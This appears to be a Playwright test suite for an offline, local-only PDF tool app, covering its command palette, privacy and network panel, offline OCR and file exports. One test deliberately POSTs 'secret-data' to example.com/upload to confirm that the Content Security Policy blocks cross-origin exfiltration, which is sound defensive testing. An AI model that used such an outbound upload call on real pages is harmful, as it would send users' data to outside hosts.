import { expect, test } from "@playwright/test";
import { readFileSync } from "node:fs";
import { PDFDocument } from "pdf-lib";
import { unzipSync, strFromU8 } from "fflate";
import {
  downloadFirstJob,
  openTool,
  pngSize,
  uploadFiles,
  waitForFirstJobDone,
} from "./utils";

test.describe("隐私、离线与产品壳", () => {
  test("首页、命令面板与实时网络面板", async ({ page }) => {
    await page.goto("/");
    await expect(page.locator("h1")).toHaveText("工作台");
    for (const name of ["合并 PDF", "PDF 转 Word", "OCR 识别", "编辑文本", "填写与签名"]) {
      await expect(page.getByText(name, { exact: true }).first()).toBeVisible();
    }
    await expect(page.getByRole("button", { name: "隐私与网络面板" })).toBeVisible();

    // command palette
    await page.keyboard.press("Control+k");
    const search = page.getByPlaceholder("搜索工具或操作…");
    await expect(search).toBeVisible();
    await search.fill("zzzz");
    await expect(page.getByText("没有找到与「zzzz」匹配的工具")).toBeVisible();
    await page.getByRole("button", { name: "清除搜索" }).click();
    await expect(search).toHaveValue("");
    await search.fill("ocr");
    await page.keyboard.press("Enter");
    await expect(page).toHaveURL(/\/tool\/ocr$/);
    await expect(page.locator("h1")).toContainText("OCR 识别");

    // privacy drawer
    await page.getByRole("button", { name: "隐私与网络面板" }).click();
    await expect(page.getByRole("heading", { name: "本机处理" })).toBeVisible();
    await expect(page.getByText("文件只在本机处理，不会上传。")).toBeVisible();
    await expect(page.getByTestId("uploaded-bytes")).toHaveText("0 B");
    await expect(page.getByTestId("external-requests")).toHaveText("0");
    await expect(page.getByText("网络记录").first()).toBeVisible();
    await page.keyboard.press("Escape");
  });

  test("转换全程仅同源 GET；CSP 阻止跨域上传且被监测记录", async ({ page, context, baseURL }) => {
    const requests: { method: string; url: string }[] = [];
    page.on("request", (request) => requests.push({ method: request.method(), url: request.url() }));
    const errors: string[] = [];
    page.on("pageerror", (e) => errors.push(e.message));
    page.on("console", (msg) => {
      if (msg.type() === "error") errors.push(msg.text());
    });

    await openTool(page, "pdf-to-images");
    await uploadFiles(page, ["simple-a.pdf"]);
    await page.getByRole("button", { name: "渲染为图片" }).click();
    await waitForFirstJobDone(page);
    await downloadFirstJob(page, "zip");

    const origin = new URL(baseURL || "http://127.0.0.1:4173").origin;
    const badMethods = requests.filter((r) => !["GET", "HEAD"].includes(r.method));
    const external = requests.filter((r) => {
      try {
        const url = new URL(r.url);
        if (url.protocol === "blob:" || url.protocol === "data:" || url.protocol === "chrome-extension:") return false;
        return url.origin !== origin;
      } catch {
        return false;
      }
    });
    expect(badMethods).toEqual([]);
    expect(external).toEqual([]);
    await page.getByRole("button", { name: "隐私与网络面板" }).click();
    await expect(page.getByTestId("uploaded-bytes")).toHaveText("0 B");
    await expect(page.getByTestId("external-requests")).toHaveText("0");
    await page.keyboard.press("Escape");

    // Attempt an external upload from the page: CSP must block it and the monitor must record the attempt.
    const outcome = await page.evaluate(async () => {
      try {
        await fetch("https://example.com/upload", { method: "POST", body: "secret-data" });
        return "sent";
      } catch {
        return "blocked";
      }
    });
    expect(outcome).toBe("blocked");
    await page.getByRole("button", { name: "隐私与网络面板" }).click();
    await expect(page.getByRole("heading", { name: "本机处理" })).toBeVisible();
    await expect(page.getByText("/upload", { exact: true }).first()).toBeVisible();
    await expect(page.getByText(/请求体 \d+ B/).first()).toBeVisible();
    await expect(page.getByText("跨域", { exact: true }).first()).toBeVisible();
    expect(errors.filter((e) => !e.includes("Content Security Policy") && !e.includes("Failed to fetch"))).toEqual([]);
  });

  test("断网后刷新并离线完成本机 OCR", async ({ page, context }) => {
    await page.goto("/");
    const privacyButton = page.getByRole("button", { name: "隐私与网络面板" });
    await expect(privacyButton).toHaveAttribute("data-offline-ready", "true", { timeout: 60_000 });

    await context.setOffline(true);
    await page.reload({ waitUntil: "domcontentloaded" });
    await expect(page.locator("h1")).toHaveText("工作台", { timeout: 30_000 });
    await expect(page.getByRole("button", { name: "隐私与网络面板" })).toHaveAttribute("data-offline-ready", "true");

    await page.goto("/tool/ocr");
    await expect(page.locator("h1")).toContainText("OCR 识别");
    await uploadFiles(page, ["scanned-en.pdf"]);
    await page.getByRole("tab", { name: "英文" }).click();
    await page.getByRole("button", { name: "开始 OCR 识别" }).click();
    const article = await waitForFirstJobDone(page, 140_000);
    await expect(article).toContainText("本机 OCR 完成");
    const { filePath } = await downloadFirstJob(page, "single");
    const text = readFileSync(filePath, "utf8").toUpperCase();
    expect(text).toContain("INVOICE");
    expect(text).toContain("PAID IN FULL");
    await context.setOffline(false);
  });

  test("离线导出 PDF 转图片与 Word 文档", async ({ page, context }) => {
    await page.goto("/");
    await expect(page.getByRole("button", { name: "隐私与网络面板" })).toHaveAttribute("data-offline-ready", "true", { timeout: 60_000 });
    await context.setOffline(true);

    // PDF → PNG
    await page.goto("/tool/pdf-to-images");
    await uploadFiles(page, ["simple-a.pdf"]);
    await page.getByRole("button", { name: "渲染为图片" }).click();
    await waitForFirstJobDone(page);
    const pngZip = await downloadFirstJob(page, "zip");
    const pngFiles = unzipSync(new Uint8Array(readFileSync(pngZip.filePath)));
    const size = pngSize(pngFiles["simple-a-p1.png"]);
    expect(size.width).toBeGreaterThan(800);

    // PDF → DOCX (local rebuild engine, heavy worker chunk must be cached)
    await page.goto("/tool/pdf-to-docx");
    await uploadFiles(page, ["report-en.pdf"]);
    await page.getByRole("button", { name: "转换为 Word 文档" }).click();
    await waitForFirstJobDone(page);
    const docx = await downloadFirstJob(page, "single");
    const files = unzipSync(new Uint8Array(readFileSync(docx.filePath)));
    const xml = strFromU8(files["word/document.xml"]);
    expect(xml).toContain("Quarterly Operations Report");
    expect(xml).toContain("North America");
    await context.setOffline(false);
  });
});
